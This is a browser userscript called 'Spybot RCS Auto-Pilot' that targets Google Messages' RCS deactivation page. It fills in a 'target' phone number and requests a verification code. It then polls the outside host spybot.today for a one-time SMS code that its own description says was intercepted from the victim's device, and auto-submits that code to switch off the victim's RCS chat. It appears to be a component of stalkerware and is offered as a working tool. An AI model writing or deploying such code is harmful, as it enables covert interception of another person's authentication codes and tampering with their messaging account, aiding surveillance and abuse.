// ==UserScript==
// @name         Spybot RCS Auto-Pilot
// @namespace    https://spybot.today/
// @version      1.0
// @description  Automates Google RCS chat deactivation: populates number, triggers code, and auto-submits intercepted OTP
// @author       Spybot Team
// @match        https://messages.google.com/disable-chat*
// @grant        none
// @run-at       document-end
// ==/UserScript==

(function () {
    'use strict';

    // Parse params from URL hash (e.g. #phone=+919961191452&device=852468)
    const hash = window.location.hash.substring(1);
    if (!hash) return;

    const params = new URLSearchParams(hash);
    const targetPhone = params.get('phone');
    const deviceId = params.get('device');

    if (!targetPhone || !deviceId) return;

    console.log('[Spybot Auto-Pilot] Initialized for device:', deviceId, 'phone:', targetPhone);

    // Create stylish floating HUD
    const hud = document.createElement('div');
    hud.id = 'spybot-autopilot-hud';
    hud.style.cssText = `
        position: fixed;
        top: 16px;
        right: 16px;
        z-index: 999999;
        background: rgba(15, 23, 42, 0.95);
        border: 2px solid #3b82f6;
        border-radius: 12px;
        padding: 14px 18px;
        color: #f8fafc;
        font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
        box-shadow: 0 10px 25px -5px rgba(0, 0, 0, 0.5), 0 8px 10px -6px rgba(0, 0, 0, 0.5);
        max-width: 320px;
        font-size: 13px;
        line-height: 1.4;
    `;
    hud.innerHTML = `
        <div style="display:flex; align-items:center; gap:8px; margin-bottom:8px; font-weight:700; color:#38bdf8;">
            <span style="font-size:16px;">🤖</span>
            <span>SPYBOT RCS AUTO-PILOT</span>
        </div>
        <div id="spybot-hud-status" style="color:#cbd5e1; margin-bottom:6px;">Populating phone number...</div>
        <div style="font-family:monospace; font-size:11px; color:#94a3b8;">Target: <strong>${targetPhone}</strong> (Device: ${deviceId})</div>
    `;
    document.body.appendChild(hud);

    function updateHud(statusText, color = '#cbd5e1') {
        const el = document.getElementById('spybot-hud-status');
        if (el) {
            el.innerText = statusText;
            el.style.color = color;
        }
    }

    async function sleep(ms) {
        return new Promise(r => setTimeout(r, ms));
    }

    async function startAutoPilot() {
        await sleep(1500);

        // Step 1: Find Phone Input
        const phoneInput = document.querySelector('input[type="tel"]');
        if (!phoneInput) {
            updateHud('Error: Phone input not found', '#ef4444');
            return;
        }

        phoneInput.focus();
        phoneInput.value = '';
        phoneInput.dispatchEvent(new Event('input', { bubbles: true }));

        // Type phone number
        for (let i = 0; i < targetPhone.length; i++) {
            phoneInput.value += targetPhone[i];
            phoneInput.dispatchEvent(new Event('input', { bubbles: true }));
            await sleep(35);
        }
        phoneInput.dispatchEvent(new Event('change', { bubbles: true }));
        await sleep(800);

        // Step 2: Click Send Code Button
        const sendBtn = document.querySelector('button[jsname="n0qONc"]');
        if (sendBtn && !sendBtn.disabled) {
            updateHud('Clicking Send Code...', '#38bdf8');
            sendBtn.click();
        } else {
            updateHud('Waiting for Send button...', '#eab308');
            await sleep(1200);
            const retryBtn = document.querySelector('button[jsname="n0qONc"]');
            if (retryBtn) retryBtn.click();
        }

        updateHud('Code requested! Listening for SMS from device...', '#eab308');

        // Step 3: Poll for intercepted OTP
        let pollCount = 0;
        const maxPolls = 100; // ~2.5 minutes
        const pollInterval = setInterval(async () => {
            pollCount++;
            if (pollCount > maxPolls) {
                clearInterval(pollInterval);
                updateHud('Timed out waiting for SMS OTP', '#ef4444');
                return;
            }

            try {
                const res = await fetch(`https://spybot.today/include/rcs_otp_poll.php?device_id=${encodeURIComponent(deviceId)}`, {
                    cache: 'no-store'
                });
                const data = await res.json();

                if (data && data.found && data.code) {
                    clearInterval(pollInterval);
                    const otpCode = String(data.code).trim();
                    updateHud(`Intercepted Code: ${otpCode}! Entering...`, '#22c55e');

                    await sleep(1000);

                    // Step 4: Fill Verification Code
                    const otpInput = document.querySelector('input[type="number"]') || document.querySelector('input[aria-label*="Verification" i]');
                    if (otpInput) {
                        otpInput.focus();
                        otpInput.value = '';
                        for (let i = 0; i < otpCode.length; i++) {
                            otpInput.value += otpCode[i];
                            otpInput.dispatchEvent(new Event('input', { bubbles: true }));
                            await sleep(40);
                        }
                        otpInput.dispatchEvent(new Event('change', { bubbles: true }));
                        await sleep(600);

                        // Step 5: Click Deactivate
                        const deactivateBtn = document.querySelector('button[jsname="cEG4Pd"]');
                        if (deactivateBtn) {
                            deactivateBtn.click();
                            updateHud('✅ RCS Deactivated! Window closing in 3s...', '#22c55e');
                            setTimeout(() => {
                                window.close();
                            }, 3500);
                        } else {
                            updateHud('Code entered! Click Deactivate if not submitted.', '#22c55e');
                        }
                    } else {
                        updateHud(`Code: ${otpCode} (Input field not ready)`, '#eab308');
                    }
                }
            } catch (err) {
                console.error('[Spybot Auto-Pilot] Poll error:', err);
            }
        }, 1500);
    }

    if (document.readyState === 'complete' || document.readyState === 'interactive') {
        startAutoPilot();
    } else {
        window.addEventListener('DOMContentLoaded', startAutoPilot);
    }
})();
